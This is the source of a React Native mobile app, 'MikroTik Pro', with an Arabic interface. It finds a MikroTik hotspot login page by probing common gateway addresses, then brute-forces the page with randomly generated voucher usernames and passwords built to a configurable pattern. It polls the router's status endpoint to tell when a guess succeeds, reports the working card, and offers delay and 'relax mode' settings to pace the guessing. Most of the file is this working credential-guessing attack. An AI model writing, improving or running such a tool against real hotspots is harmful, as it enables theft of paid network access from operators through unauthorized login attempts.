import React, { useState, useRef } from 'react';
import { SafeAreaView, Text, View, StyleSheet, TextInput, TouchableOpacity, ScrollView, Switch, Vibration, Alert, Modal } from 'react-native';
import { WebView } from 'react-native-webview';

const STATUS_PATH = "/status?var=callBack";
const FRESH_UPTIME_SECONDS = 15;
const USER_AGENT = "Mozilla/5.0 (Linux; Android 13; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36";

const CustomSlider = ({ value, min, max, step, onChange, display }) => (
  <View style={{ flexDirection: 'row', alignItems: 'center', marginVertical: 10 }}>
    <TouchableOpacity style={styles.sliderBtn} onPress={() => onChange(Math.max(min, Math.round((value - step) * 10) / 10))}>
      <Text style={styles.sliderBtnText}>-</Text>
    </TouchableOpacity>
    <Text style={styles.sliderValue}>{display}</Text>
    <TouchableOpacity style={styles.sliderBtn} onPress={() => onChange(Math.min(max, Math.round((value + step) * 10) / 10))}>
      <Text style={styles.sliderBtnText}>+</Text>
    </TouchableOpacity>
  </View>
);

export default function App() {
  const [url, setUrl] = useState('http://t.net/login');
  const [networkName, setNetworkName] = useState('my_network');
  
  const [networkType, setNetworkType] = useState('1');
  const [charSet, setCharSet] = useState('1');
  const [length, setLength] = useState('4');
  const [prefix, setPrefix] = useState('');
  const [middle, setMiddle] = useState('');
  const [suffix, setSuffix] = useState('');
  const [allowedDigits, setAllowedDigits] = useState('');
  
  const [attempts, setAttempts] = useState('100');
  const [waitDelay, setWaitDelay] = useState(0.2);
  const [isRelaxMode, setIsRelaxMode] = useState(false);
  
  const [logs, setLogs] = useState('التطبيق جاهز...');
  const [isRunning, setIsRunning] = useState(false);
  const [isPaused, setIsPaused] = useState(false);
  const [foundCards, setFoundCards] = useState([]);
  const [last8, setLast8] = useState([]);
  const [progress, setProgress] = useState(0);
  const [showDevTools, setShowDevTools] = useState(false);
  const [testCard, setTestCard] = useState('');
  
  const [showBrowser, setShowBrowser] = useState(false);
  const [browserUrl, setBrowserUrl] = useState('');

  const stopRef = useRef(false);
  const pauseRef = useRef(false);
  const historyRef = useRef(new Set());
  const totalAttemptsRef = useRef(0);

  const getChars = (type, allowed) => {
    if (allowed && allowed.trim() !== '') return allowed.trim();
    if (type === '1') return "0123456789";
    if (type === '2') return "abcdefghijklmnopqrstuvwxyz";
    return "1234567890abcdefghijklmnopqrstuvwxyz";
  };

  const generateString = (chars, len) => {
    if (chars === "0123456789") {
      const max = Math.pow(10, len) - 1;
      const num = Math.floor(Math.random() * (max + 1));
      return String(num).padStart(len, '0');
    } else {
      let res = "";
      let c = chars;
      while (c.length < len) c += chars;
      for (let i = 0; i < len; i++) res += c.charAt(Math.floor(Math.random() * c.length));
      return res;
    }
  };

  const generateVoucher = () => {
    for (let a = 0; a < 100; a++) {
      const uLen = (parseInt(length) || 4) - (prefix.length + middle.length + suffix.length);
      const uChars = getChars(charSet, allowedDigits);
      const userBody = generateString(uChars, uLen > 0 ? uLen : 1);
      
      const half1 = Math.floor(userBody.length / 2);
      const part1 = userBody.substring(0, half1);
      const part2 = userBody.substring(half1);
      
      const username = prefix + part1 + middle + part2 + suffix;
      
      let password = "";
      if (networkType === '2') password = username;
      else if (networkType === '3') {
        const pLen = (parseInt(length) || 4) - (prefix.length + middle.length + suffix.length);
        password = generateString(getChars(charSet, ''), pLen);
      }
      
      const key = `${username}|${password}`;
      if (!historyRef.current.has(key)) {
        historyRef.current.add(key);
        return { username, password };
      }
    }
    return null;
  };

  const parseUptime = (s) => {
    if (!s) return -1;
    const cleanStr = String(s).replace(/\s+/g, '');
    const m = cleanStr.match(/^(?:(\d+)d)?(?:(\d+)h)?(?:(\d+)m)?(?:(\d+)s)?$/);
    if (!m) return -1;
    return (parseInt(m[1]||0) * 86400) + (parseInt(m[2]||0) * 3600) + (parseInt(m[3]||0) * 60) + parseInt(m[4]||0);
  };

  const statusActive = (st) => {
    if (!st) return false;
    const li = String(st.logged_in || '').toLowerCase();
    if (!(li === 'yes' || li === 'true' || li === '1' || li === 'on')) return false;
    const ip = String(st.ip || '').trim();
    const uptime = String(st.uptime || '').trim();
    const user = String(st.username || '').trim();
    if (user && user !== '-' && user !== 'N/A') return true;
    if (ip && ip !== '-' && uptime && uptime !== '-') return true;
    return false;
  };

  const getStatus = async (baseUrl, cookieStr) => {
    try {
      const headers = { 'Accept': 'application/json', 'User-Agent': USER_AGENT };
      if (cookieStr) headers['Cookie'] = cookieStr;
      const res = await fetch(baseUrl + STATUS_PATH, { headers });
      const text = await res.text();
      const s = text.indexOf('{'), e = text.lastIndexOf('}');
      if (s !== -1 && e > s) {
        try { return JSON.parse(text.substring(s, e + 1)); } catch(err) { return null; }
      }
      return null;
    } catch { return null; }
  };

  const readRealUsername = async (baseUrl, cookieStr) => {
    try {
      const urls = [baseUrl + '/status', baseUrl + '/', baseUrl + '/status?var=callBack'];
      for (let u of urls) {
        const res = await fetch(u, { headers: { 'User-Agent': USER_AGENT, 'Cookie': cookieStr } });
        const html = await res.text();
        const m1 = html.match(/"username"\s*:\s*"([^"]+)"/);
        if (m1) return m1[1];
        const m2 = html.match(/name=["']username["'][^>]*value=["']([^"']+)["']/);
        if (m2) return m2[1];
        const m3 = html.match(/<td[^>]*>\s*[Uu]sername\s*<\/td>\s*<td[^>]*>\s*([^<\s]+)/);
        if (m3) return m3[1];
        const m4 = html.match(/logged[ -]?in\s+as\s+["']?([A-Za-z0-9._-]+)/);
        if (m4) return m4[1];
      }
      return null;
    } catch { return null; }
  };

  // 🌟 الإصلاح 1: البحث يبدأ بالرابط المكتوب في المربع
  const handleVerify = async () => {
    setLogs("⏳ جاري فحص الشبكة والبحث...");
    
    let manualUrl = url.trim();
    if (!manualUrl.startsWith('http')) manualUrl = 'http://' + manualUrl;
    manualUrl = manualUrl.split('/login')[0];

    let targets = [manualUrl, 'http://t.net', 'http://7.7.7.7', 'http://10.0.0.1', 'http://10.5.50.1', 'http://192.168.1.1', 'http://192.168.0.1', 'http://192.168.8.1', 'http://192.168.43.1', 'http://192.168.100.1'];
    targets = [...new Set(targets)]; // إزالة التكرار

    for (let target of targets) {
      try {
        const st = await getStatus(target);
        if (st && (st.logged_in !== undefined || st.uptime !== undefined)) {
          setUrl(`${target}/login`);
          setLogs(`✅ تم اكتشاف شبكة الهوت سبوت بنجاح!\nالرابط: ${target}/login`);
          return;
        }
        
        const res = await fetch(`${target}/login`, { headers: { 'User-Agent': USER_AGENT } });
        const text = await res.text();
        if (text.includes('name="username"') || text.includes('name=\'username\'') || text.includes('/login')) {
          setUrl(`${target}/login`);
          setLogs(`✅ تم اكتشاف صفحة الدخول بنجاح!\nالرابط: ${target}/login`);
          return;
        }
      } catch (e) {}
    }
    setLogs('⚠️ لم يتم اكتشاف الرابط تلقائياً. تأكد من اتصالك أو أدخل الرابط يدوياً.');
  };

  const checkVoucher = async (voucher, baseUrl) => {
    const { username, password } = voucher;
    let sessionCookie = `username=${username}; password=${password || ''}`;

    const before = await getStatus(baseUrl, sessionCookie);
    const beforeUptime = before ? parseUptime(before.uptime) : -1;
    const beforeActive = statusActive(before);

    try {
      await fetch(baseUrl + '/login', {
        method: 'POST',
        headers: { 
          'Content-Type': 'application/x-www-form-urlencoded',
          'User-Agent': USER_AGENT,
          'Cookie': sessionCookie,
          'Referer': baseUrl + '/login'
        },
        body: `username=${encodeURIComponent(username)}&password=${encodeURIComponent(password || '')}&dst=${encodeURIComponent(baseUrl + '/')}&popup=true`
      });
    } catch (e) {}

    const checks = [150, 200, 250, 300, 400, 500, 700, 900];
    for (let i = 0; i < checks.length; i++) {
      await new Promise(r => setTimeout(r, checks[i]));
      
      const afterJson = await getStatus(baseUrl, sessionCookie);
      if (!afterJson) continue;
      
      let user = String(afterJson.username || '').trim();
      const nowUptime = parseUptime(afterJson.uptime);
      const nowActive = statusActive(afterJson);
      
      let signal = false;
      if (user && user !== '-' && user === username) signal = true;
      if (nowActive && beforeUptime > 30 && nowUptime >= 0 && nowUptime <= FRESH_UPTIME_SECONDS) signal = true;
      if (nowActive && !beforeActive) signal = true;
      
      if (!signal) continue;
      
      const realUser = await readRealUsername(baseUrl, sessionCookie);
      if (realUser && realUser !== '-' && realUser !== 'N/A') {
        user = realUser;
      } else if (!user || user === '-') {
        user = username;
      }
      
      return { success: true, status: afterJson, realUser: user };
    }
    return { success: false, status: null };
  };

  // 🌟 الإصلاح 2: تغليف المحرك بـ try/catch لمنع الخروج المفاجئ
  const startEngine = async () => {
    if (isRunning) return;
    setIsRunning(true); setIsPaused(false); setFoundCards([]); stopRef.current = false; pauseRef.current = false;
    
    try {
      let baseUrl = url.trim();
      if (!baseUrl.startsWith('http')) baseUrl = 'http://' + baseUrl;
      baseUrl = baseUrl.split('/login')[0];
      
      setLogs("⏳ جاري قراءة الحالة الأولية (هل يوجد كرت مسجل؟)...");
      
      const initJson = await getStatus(baseUrl);
      if (statusActive(initJson)) {
        let u = String(initJson.username || '').trim();
        if (!u || u === '-' || u === 'N/A') {
          u = await readRealUsername(baseUrl, '');
        }
        if (u && u !== '-' && u !== 'N/A') {
          setFoundCards([u]);
          setLogs(`✅ يوجد كرت مسجل بالفعل على الشبكة!\nالكرت: ${u}`);
          setIsRunning(false);
          try { Vibration.vibrate(1000); } catch(e) {}
          Alert.alert("✅ كرت نشط!", `الكرت: ${u}`);
          return;
        }
      }
      
      const count = parseInt(attempts) || 100;
      const delayMs = (parseFloat(waitDelay) || 0.2) * 1000;
      
      setLogs(`بدء المحرك...\nانتظار: ${waitDelay}s`);

      const worker = async () => {
        while (!stopRef.current) {
          if (pauseRef.current) { await new Promise(r => setTimeout(r, 200)); continue; }
          if (totalAttemptsRef.current >= count) break;
          const v = generateVoucher();
          if (!v) { setLogs('استُنفدت الاحتمالات!'); break; }
          
          totalAttemptsRef.current++;
          const n = totalAttemptsRef.current;
          setProgress(Math.round((n / count) * 100));
          setLast8(prev => [{ u: v.username, p: v.password }, ...prev].slice(0, 8));
          
          const res = await checkVoucher(v, baseUrl);
          
          if (res.success) {
            setFoundCards(prev => [...prev, res.realUser]);
            setLogs(prev => `🎉 الكرت الصحيح: ${res.realUser}\n` + prev);
            try { Vibration.vibrate(1000); } catch(e) {}
            Alert.alert("🎉 كرت صحيح!", `الكرت: ${res.realUser}`);
            stopRef.current = true;
            break;
          }
          
          if (isRelaxMode && n % 50 === 0) await new Promise(r => setTimeout(r, 3000));
          await new Promise(r => setTimeout(r, delayMs + 50));
        }
      };
      
      await worker();
      setIsRunning(false);
      setLogs(prev => `انتهى. الإجمالي: ${totalAttemptsRef.current}\n` + prev);
    } catch (error) {
      setLogs(`❌ حدث خطأ غير متوقع أثناء التشغيل: ${error.message}`);
      setIsRunning(false);
    }
  };

  const clearHistory = () => {
    historyRef.current.clear();
    totalAttemptsRef.current = 0;
    setFoundCards([]);
    setLast8([]);
    setProgress(0);
    setLogs('تم مسح جميع البيانات والمحاولات بنجاح.');
  };

  const testConnection = async () => {
    let baseUrl = url.trim();
    if (!baseUrl.startsWith('http')) baseUrl = 'http://' + baseUrl;
    baseUrl = baseUrl.split('/login')[0];
    setLogs(`⏳ فحص الرابط: ${baseUrl}...`);
    try {
      const res = await fetch(baseUrl + STATUS_PATH, { headers: { 'User-Agent': USER_AGENT }});
      const text = await res.text();
      setLogs(`✅ الاستجابة:\n${text}`);
    } catch (e) {
      setLogs(`❌ فشل الاتصال:\n${e.message}`);
    }
  };

  const testSingleCard = async () => {
    if (!testCard) return setLogs("⚠️ يرجى كتابة كرت صحيح للتجربة أولاً.");
    setLogs(`⏳ جاري تجربة الكرت: ${testCard}...`);
    let baseUrl = url.trim();
    if (!baseUrl.startsWith('http')) baseUrl = 'http://' + baseUrl;
    baseUrl = baseUrl.split('/login')[0];
    
    const res = await checkVoucher({ username: testCard, password: '' }, baseUrl);
    if (res.success) {
      setLogs(`✅ الكرت (${res.realUser}) صحيح 100%!\nالبيانات: ${JSON.stringify(res.status)}`);
    } else {
      setLogs(`❌ الكرت (${testCard}) فشل. الراوتر لم يتعرف عليه.`);
    }
  };

  return (
    <SafeAreaView style={styles.container}>
      <ScrollView contentContainerStyle={styles.scroll}>
        <Text style={styles.headerTitle}>MikroTik Pro</Text>
        <Text style={styles.headerSub}>النسخة الحقيقية V14 (Nexora)</Text>

        <View style={styles.card}>
          <Text style={styles.cardTitle}>① إعدادات الشبكة</Text>
          <TextInput style={styles.input} value={url} onChangeText={setUrl} placeholder="رابط الدخول" />
          <View style={styles.row}>
            <TouchableOpacity style={styles.btnVerify} onPress={handleVerify}><Text style={styles.btnText}>🔍 تحقق تلقائي</Text></TouchableOpacity>
            <TouchableOpacity style={styles.btnLogin} onPress={() => { setBrowserUrl(url); setShowBrowser(true); }}><Text style={styles.btnText}>🌐 دخول للصفحة</Text></TouchableOpacity>
          </View>
          <TextInput style={styles.input} value={networkName} onChangeText={setNetworkName} placeholder="اسم الشبكة" />
        </View>

        <View style={styles.card}>
          <Text style={styles.cardTitle}>② نمط الكرت</Text>
          <View style={styles.row}>
            <TouchableOpacity style={[styles.btnSmall, charSet==='1' && styles.btnActive]} onPress={() => setCharSet('1')}><Text style={styles.btnText}>أرقام</Text></TouchableOpacity>
            <TouchableOpacity style={[styles.btnSmall, charSet==='2' && styles.btnActive]} onPress={() => setCharSet('2')}><Text style={styles.btnText}>حروف</Text></TouchableOpacity>
            <TouchableOpacity style={[styles.btnSmall, charSet==='3' && styles.btnActive]} onPress={() => setCharSet('3')}><Text style={styles.btnText}>الاثنين</Text></TouchableOpacity>
          </View>
          <TextInput style={styles.input} value={length} onChangeText={setLength} placeholder="الطول الإجمالي" keyboardType="numeric" />
          <TextInput style={styles.input} value={prefix} placeholder="البداية الثابتة" onChangeText={setPrefix} />
          <TextInput style={styles.input} value={middle} placeholder="المنتصف الثابت" onChangeText={setMiddle} />
          <TextInput style={styles.input} value={suffix} onChangeText={setSuffix} placeholder="النهاية الثابتة" />
          <TextInput style={styles.input} value={allowedDigits} onChangeText={setAllowedDigits} placeholder="الأرقام المسموحة (مثال: 12345)" />
        </View>

        <View style={styles.card}>
          <Text style={styles.cardTitle}>③ الأداء</Text>
          <Text style={styles.label}>الانتظار (0.1-2.0s)</Text>
          <CustomSlider value={waitDelay} min={0.1} max={2.0} step={0.1} onChange={setWaitDelay} display={`${waitDelay.toFixed(1)}s`} />
          <TextInput style={styles.input} value={attempts} onChangeText={setAttempts} placeholder="عدد المحاولات" keyboardType="numeric" />
          <View style={styles.row}>
            <Text style={styles.label}>وضع الاسترخاء (3s كل 50)</Text>
            <Switch value={isRelaxMode} onValueChange={setIsRelaxMode} />
          </View>
        </View>

        <View style={styles.row}>
          <TouchableOpacity style={[styles.btn, styles.btnStart]} onPress={startEngine} disabled={isRunning}><Text style={styles.btnText}>▶ ابدأ</Text></TouchableOpacity>
          <TouchableOpacity style={[styles.btn, styles.btnPause]} onPress={() => { setIsPaused(!isPaused); pauseRef.current = !isPaused; }} disabled={!isRunning}><Text style={styles.btnText}>{isPaused ? '▶ استئناف' : '⏸ إيقاف'}</Text></TouchableOpacity>
          <TouchableOpacity style={[styles.btn, styles.btnStop]} onPress={() => { stopRef.current = true; setIsRunning(false); }} disabled={!isRunning}><Text style={styles.btnText}>⏹ إنهاء</Text></TouchableOpacity>
        </View>

        <View style={styles.row}>
          <TouchableOpacity style={[styles.btn, {backgroundColor: '#FF5722'}]} onPress={clearHistory}><Text style={styles.btnText}>🗑 مسح السجل والبيانات</Text></TouchableOpacity>
        </View>

        <View style={styles.progressBg}><View style={[styles.progressFill, {width: `${progress}%`}]} /></View>

        {foundCards.length > 0 && (
          <View style={styles.greenCard}>
            <Text style={styles.greenText}>🎫 الكروت الناجحة:</Text>
            {foundCards.map((c, i) => <Text key={i} style={styles.greenText}>{c}</Text>)}
          </View>
        )}

        <View style={styles.card}>
          <Text style={styles.cardTitle}>⏱ آخر 8 محاولات</Text>
          {last8.map((it, i) => <Text key={i} style={styles.logText}>{it.u} | {it.p || '-'}</Text>)}
        </View>

        <TouchableOpacity style={styles.btnDev} onPress={() => setShowDevTools(!showDevTools)}><Text style={styles.btnText}>🛠 أدوات المطور</Text></TouchableOpacity>
        {showDevTools && (
          <View style={styles.cardLog}>
            <TouchableOpacity style={[styles.btnVerify, {marginTop: 10, marginRight: 0}]} onPress={testConnection}>
              <Text style={styles.btnText}>🔍 فحص استجابة الراوتر (JSON)</Text>
            </TouchableOpacity>
            <Text style={[styles.logText, {marginTop: 15}]}>اختبار كرت صحيح (للتأكد):</Text>
            <TextInput style={styles.input} value={testCard} onChangeText={setTestCard} placeholder="اكتب كرتاً تعرف أنه صحيح" />
            <TouchableOpacity style={[styles.btnVerify, {marginRight: 0, backgroundColor: '#00E676'}]} onPress={testSingleCard}>
              <Text style={styles.btnText}>🧪 تجربة الكرت الآن</Text>
            </TouchableOpacity>
          </View>
        )}

        <View style={styles.cardLog}>
          <Text style={styles.cardTitle}>📋 السجل</Text>
          <Text style={styles.logText}>{logs}</Text>
        </View>
      </ScrollView>

      <Modal visible={showBrowser} animationType="slide" onRequestClose={() => setShowBrowser(false)}>
        <SafeAreaView style={{ flex: 1, backgroundColor: '#0B0F19' }}>
          <View style={{ flexDirection: 'row', padding: 10, backgroundColor: '#151C2C' }}>
            <TouchableOpacity style={styles.btnCloseBrowser} onPress={() => setShowBrowser(false)}>
              <Text style={{ color: '#FFF', fontWeight: 'bold' }}>إغلاق المتصفح</Text>
            </TouchableOpacity>
            <Text style={{ color: '#00E5FF', flex: 1, textAlign: 'right', paddingTop: 8 }}>صفحة الدخول</Text>
          </View>
          <WebView source={{ uri: browserUrl }} style={{ flex: 1 }} mixedContentMode="always" javaScriptEnabled={true} domStorageEnabled={true} />
        </SafeAreaView>
      </Modal>

    </SafeAreaView>
  );
}

const styles = StyleSheet.create({
  container: { flex: 1, backgroundColor: '#0B0F19' },
  scroll: { padding: 15 },
  headerTitle: { fontSize: 26, fontWeight: 'bold', color: '#00E5FF', textAlign: 'center', marginTop: 10 },
  headerSub: { fontSize: 14, color: '#8892B0', textAlign: 'center', marginBottom: 20 },
  card: { backgroundColor: '#151C2C', padding: 15, borderRadius: 12, marginBottom: 15, borderWidth: 1, borderColor: '#233148' },
  cardTitle: { color: '#00E5FF', fontSize: 15, marginBottom: 10, fontWeight: 'bold' },
  input: { backgroundColor: '#0B0F19', color: '#FFF', padding: 10, borderRadius: 8, marginBottom: 10, borderWidth: 1, borderColor: '#233148' },
  row: { flexDirection: 'row', justifyContent: 'space-between', marginBottom: 10, alignItems: 'center' },
  btnSmall: { backgroundColor: '#233148', padding: 10, borderRadius: 8, flex: 1, marginHorizontal: 2, alignItems: 'center' },
  btnActive: { backgroundColor: '#00E5FF' },
  btnVerify: { backgroundColor: '#00E5FF', padding: 12, borderRadius: 8, flex: 1, marginRight: 5, alignItems: 'center' },
  btnLogin: { backgroundColor: '#233148', padding: 12, borderRadius: 8, flex: 1, marginLeft: 5, alignItems: 'center' },
  btn: { padding: 15, borderRadius: 8, alignItems: 'center', flex: 1, marginHorizontal: 2 },
  btnStart: { backgroundColor: '#00E676' },
  btnPause: { backgroundColor: '#FFC107' },
  btnStop: { backgroundColor: '#FF1744' },
  btnCloseBrowser: { backgroundColor: '#FF1744', padding: 8, borderRadius: 6, alignItems: 'center', width: 120 },
  btnText: { color: '#000', fontWeight: 'bold', fontSize: 12 },
  label: { color: '#8892B0', marginBottom: 5, fontSize: 13 },
  progressBg: { height: 10, backgroundColor: '#233148', borderRadius: 5, marginVertical: 15, overflow: 'hidden' },
  progressFill: { height: '100%', backgroundColor: '#00E5FF' },
  greenCard: { backgroundColor: '#00E676', padding: 20, borderRadius: 12, marginBottom: 15 },
  greenText: { color: '#000', fontWeight: 'bold', fontSize: 16, marginBottom: 5 },
  cardLog: { backgroundColor: '#0B0F19', padding: 15, borderRadius: 12, marginBottom: 15, borderWidth: 1, borderColor: '#233148', minHeight: 80 },
  logText: { color: '#64FFDA', fontFamily: 'monospace', marginTop: 5, fontSize: 13 },
  btnDev: { backgroundColor: '#233148', padding: 12, borderRadius: 8, alignItems: 'center', marginBottom: 15 },
  sliderBtn: { backgroundColor: '#00E5FF', padding: 8, borderRadius: 6, width: 40, alignItems: 'center' },
  sliderBtnText: { color: '#000', fontWeight: 'bold', fontSize: 16 },
  sliderValue: { color: '#00E5FF', fontWeight: 'bold', fontSize: 16, flex: 1, textAlign: 'center' },
});
